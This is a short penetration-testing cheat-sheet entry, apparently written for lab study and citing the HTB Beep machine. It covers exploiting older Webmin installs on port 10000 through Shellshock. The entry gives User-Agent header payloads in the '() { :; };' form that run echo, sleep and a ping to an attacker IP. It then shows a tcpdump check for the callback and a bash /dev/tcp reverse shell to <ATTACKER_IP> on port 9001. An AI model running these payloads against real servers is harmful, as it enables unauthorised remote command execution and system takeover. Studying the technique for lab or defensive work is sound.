# Port 10000 - Webmin

Webmin uses CGI files and older versions are vulnerable to **Shellshock** (e.g., HTB Beep).

Intercept a login request in Burp Suite and modify the `User-Agent` header:

```text
() { :; }; /bin/echo hello
() { :; }; sleep 10
() { :; }; ping -c 1 <ATTACKER_IP>
```

Verify ICMP with:

```bash
sudo tcpdump -i tun0 -v
```

Reverse shell payload:

```bash
sh -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1
```
